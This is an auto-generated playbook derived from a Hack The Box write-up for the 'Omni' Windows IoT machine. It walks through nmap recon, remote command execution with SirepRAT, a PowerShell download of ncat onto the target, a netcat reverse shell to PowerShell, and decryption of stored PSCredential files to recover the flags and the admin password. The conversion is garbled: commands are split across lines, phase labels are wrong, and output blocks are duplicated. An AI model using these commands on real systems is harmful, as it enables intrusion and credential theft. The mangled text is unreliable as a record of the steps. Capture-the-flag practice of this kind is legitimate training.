# Omni - Write-up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0BEE73CAC722C1C4`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Omni/omni-HTB-WU-noraj.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Omni/omni-HTB-WU-noraj.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for Omni - Write-up.

## Concept

Reproduce the documented solution for Omni - Write-up and recover the flag.

## Objective

Reproduce the documented solution for Omni - Write-up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Port & service discovery scan with nmap:
- So we can now executed the tool:
- Defender will block it since we’re on Windows 10. So let’s use ncat instead.
- Launching the ncat I had a compatibility error. Let’s check the architecture:

## Tools

nmap, netcat, python, file, git

## Phases

### recon: Port & service discovery scan with nmap:

→ , , →

```bash
Nmap scan report for {target_ip}
Host is up (0.023s latency).
Not shown: 65529 filtered ports
PORT
STATE SERVICE VERSION
135/tcp
open msrpc
Microsoft Windows RPC
5985/tcp open upnp
Microsoft IIS httpd
8080/tcp open upnp
Microsoft IIS httpd
| http-auth:
| HTTP/1.1 401 Unauthorized\x0D
|_ Basic realm=Windows Device Portal
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Site doesn't have a title.
29817/tcp open unknown
29819/tcp open arcserve ARCserve Discovery
29820/tcp open unknown
1 service unrecognized despite returning data. If you know the service/version, please submit
the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
```

**Expected:** # Nmap 7.80 scan initiated Tue Oct 13 20:58:56 2020 as: nmap -sSVC -p- -oA nmap_full -v
{target_ip}
...
SF-Port29820-TCP:V=7.80%I=7%D=10/13%Time=5F85F960%P=x86_64-unknown-linux-g
SF:nu%r(NULL,10,"\*LY\xa5\xfb
...
\x04G\xa9m\x1c\xc9}\xc8O\x12")%r(GenericLine
SF:s,10,"\*LY\xa5\xfb
...
\x04G\xa9m\x1c\xc9}\xc8O\x12")%r(Help,10,"\*LY\xa5\x
SF:fb
...
\x04G\xa9m\x1c\xc9}\xc8O\x12")%r(JavaRMI,10,"\*LY\xa5\xfb
...
\x04G\xa9m
SF:\x1c\xc9}\xc8O\x12");
Service Info: Host: PING; OS: Windows; CPE: cpe:/o:microsoft:windows

### analysis: So we can now executed the tool:

→ ,

**Expected:** $ python SirepRAT.py {target_ip} LaunchCommandWithOutput --return_output --cmd
"C:\Windows\System32\hostname.exe"
...

### analysis: Defender will block it since we’re on Windows 10. So let’s use ncat instead.

, → , →

**Expected:** $ python SirepRAT.py {target_ip} LaunchCommandWithOutput --return_output --cmd
"C:\Windows\System32\cmd.exe" --args " /c powershell Invoke-Webrequest -OutFile
...
C:\Windows\temp\ncat.exe -Uri http://{target_ip}:9999/ncat.exe"
...

### analysis: Launching the ncat I had a compatibility error. Let’s check the architecture:

→ ,

**Expected:** $ python SirepRAT.py {target_ip} LaunchCommandWithOutput --return_output --cmd
"C:\Windows\System32\cmd.exe" --args ' /c powershell $env:PROCESSOR_ARCHITECTURE'
...

### exploitation: So I uploaded the 64 bits version the same way and executed it:

, → , →

**Expected:** $ python SirepRAT.py {target_ip} LaunchCommandWithOutput --return_output --cmd
"C:\Windows\System32\cmd.exe" --args " /c C:\Windows\temp\nc64.exe {target_ip} 9999 -e
...
powershell"

### analysis: Let’s browse their directories:

→ , , →

```bash
PS C:\windows\system32> gc C:\Data\Users\app\user.txt

System.Management.Automation.PSCredential
System.Object

System.Management.Automation.PSCredential

flag
01000000d08c9ddf0115d1118c7a00c04fc297eb010000009e131d78fe272140835db3caa288536400000000020000000000106600000001000020000000ca1d29ad4939e04e514d26b9706a29aa403cc131a863dc57d7d69ef398e0731a000000000e800000000200002
```

**Expected:** 0000000eec9b13a75b6fd2ea6fd955909f9927dc2e77d41b19adde3951ff936d4a68ed750000000c6cb131e1a37a21b8eef7c34c053d034a3bf86efebefd8ff075f4e1f8cc00ec156fe26b4303047cee7764912eb6f85ee34a386293e78226a766a0e5d7b745a84b8f839dacee4fe6ffb6bb1cb53146c6340000000e3a43dfe678e3c6fc196e434106f1207e25c3b3b0ea37bd9e779cdd92bd44be23aaea507b6cf2b614c7c2e71d211990af0986d008a36c133c36f4da2f9406ae7

...

### analysis: Let’s browse their directories: (command 2)

→ , , →

```bash
PS C:\windows\system32> gc C:\Data\Users\administrator\root.txt

System.Management.Automation.PSCredential
System.Object

System.Management.Automation.PSCredential

flag
01000000d08c9ddf0115d1118c7a00c04fc297eb0100000011d9a9af9398c648be30a7dd764d1f3a000000000200000000001066000000010000200000004f4016524600b3914d83c0f88322cbed77ed3e3477dfdc9df1a2a5822021439b000000000e8000000002000020000000dd198d09b343e3b6fcb9900b77eb64372126aea207594bbe5bb76bf6ac5b57f4500000002e94c4a2d8f0079b37b33a75c6ca83efadabe077816aa2221ff887feb2aa08500f3cf8d8c5b445ba2815c5e9424926fca73fb4462a6a706406e3fc0d148b798c71052fc82db4c4be29ca8f78f0233464400000008537cfaacb6f689ea353aa5b44592cd4963acbf5c2418c31a49bb5c0e76fcc3692adc330a85e8d8d856b62f35d8692437c2f1b40ebbf5971cd260f738dada1a7
```

**Expected:** 0000000eec9b13a75b6fd2ea6fd955909f9927dc2e77d41b19adde3951ff936d4a68ed750000000c6cb131e1a37a21b8eef7c34c053d034a3bf86efebefd8ff075f4e1f8cc00ec156fe26b4303047cee7764912eb6f85ee34a386293e78226a766a0e5d7b745a84b8f839dacee4fe6ffb6bb1cb53146c6340000000e3a43dfe678e3c6fc196e434106f1207e25c3b3b0ea37bd9e779cdd92bd44be23aaea507b6cf2b614c7c2e71d211990af0986d008a36c133c36f4da2f9406ae7

...

### analysis: 2021-01-31

, →

```bash
PS C:\windows\system32> gc C:\Data\Users\app\iot-admin.xml
gc C:\Data\Users\app\iot-admin.xml

System.Management.Automation.PSCredential
System.Object

System.Management.Automation.PSCredential

omni\administrator
01000000d08c9ddf0115d1118c7a00c04fc297eb010000009e131d78fe272140835db3caa28853640000000002000000000010660000000100002000000000855856bea37267a6f9b37f9ebad14e910d62feb252fdc98a48634d18ae4ebe000000000e80000000020000200000000648cd59a0cc43932e3382b5197a1928ce91e87321c0d3d785232371222f554830000000b6205d1abb57026bc339694e42094fd7ad366fe93cbdf1c8c8e72949f56d7e84e40b92e90df02d635088d789ae52c0d640000000403cfe531963fc59aa5e15115091f6daf994d1afb3c2643c945f2f4b8f15859703650f2747a60cf9e70b56b91cebfab773d0ca89a57553ea1040af3ea3085c27
```

### exploitation: So let’s try the decrypt command directly

→ ,

**Expected:** powershell
$credential
=
Import-CliXml
-Path U:\Users\app\user.
txt
;
$credential
.
GetNetworkCredential
().
Password
...
7cfd50f6bc34db3204898f1505ad9d70

### analysis: Now let’s do the same with the admin account.

, →

**Expected:** powershell
$credential
=
Import-CliXml
-Path U:\Users\administrator\root.
txt
;
$credential
.
GetNetworkCredential
().
Password
...
5dbdce5569e2c4708617c0ce6e9bf11d

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Omni/omni-HTB-WU-noraj.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Omni/omni-HTB-WU-noraj.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
